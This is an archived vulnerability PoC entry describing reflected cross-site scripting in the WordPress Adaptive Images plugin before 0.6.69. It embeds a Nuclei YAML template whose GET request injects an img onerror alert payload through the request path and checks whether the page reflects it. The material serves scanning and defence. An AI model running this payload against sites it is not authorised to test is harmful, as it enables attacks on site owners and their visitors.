---
title: 'wp-adaptive-xss: WordPress Adaptive Images < 0.6.69 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Adaptive Images
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-adaptive-xss.yaml
biupoc_url: https://poc.biu.life/ti/ksgFwE_PMTs8YFHbMxTANzTyiJEBhpyRuTnkWT-SAInGCkqRZLMWGG0sKLVu51elNqMAxBV3xgdInV-ukLYli3IyCuy4wS6nsoUnSIugCTx8aCYQwSV7vrl26_U
references:
- https://wpscan.com/vulnerability/eef137af-408c-481c-8493-afe6ee2105d0/
- https://solidwp.com/blog/wordpress-vulnerability-report-january-19-2022/
---

# wp-adaptive-xss: WordPress Adaptive Images < 0.6.69 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ksgFwE_PMTs8YFHbMxTANzTyiJEBhpyRuTnkWT-SAInGCkqRZLMWGG0sKLVu51elNqMAxBV3xgdInV-ukLYli3IyCuy4wS6nsoUnSIugCTx8aCYQwSV7vrl26_U) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Adaptive Images
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Adaptive Images < 0.6.69 is susceptible to cross-site scripting because the plugin does not sanitize and escape the REQUEST_URI before outputting it back in a page.

## PoC

```yaml
id: wp-adaptive-xss

info:
  name: WordPress Adaptive Images < 0.6.69 - Cross-Site Scripting
  author: dhiyaneshDK
  severity: high
  description: WordPress Adaptive Images < 0.6.69 is susceptible to cross-site scripting because the plugin does not sanitize and escape the REQUEST_URI before outputting it back in a page.
  reference:
    - https://wpscan.com/vulnerability/eef137af-408c-481c-8493-afe6ee2105d0
    - https://plugins.trac.wordpress.org/changeset/2655683
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    max-request: 1
  tags: wpscan,wordpress,xss,wp-plugin,wp,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/adaptive-images/adaptive-images-script.php/%3Cimg/src/onerror=alert(document.domain)%3E/?debug=true"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '<img/src/onerror=alert(document.domain)>'
          - '<td>Image</td>'
        condition: and

      - type: word
        part: header
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100ed826d83a7ce2528834d075a47d90edb27c71bfd69d0ff57fd8618a5cd2554da0221009ce1e571dd82b8abda9e0f3f8bff73d3e7ce9df22a904348e139c80f221723ff:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-adaptive-xss-wordpress-adaptive-images-0-6-69-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-adaptive-xss-wordpress-adaptive-images-0-6-69-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-adaptive-xss.yaml
- https://wpscan.com/vulnerability/eef137af-408c-481c-8493-afe6ee2105d0/
- https://solidwp.com/blog/wordpress-vulnerability-report-january-19-2022/
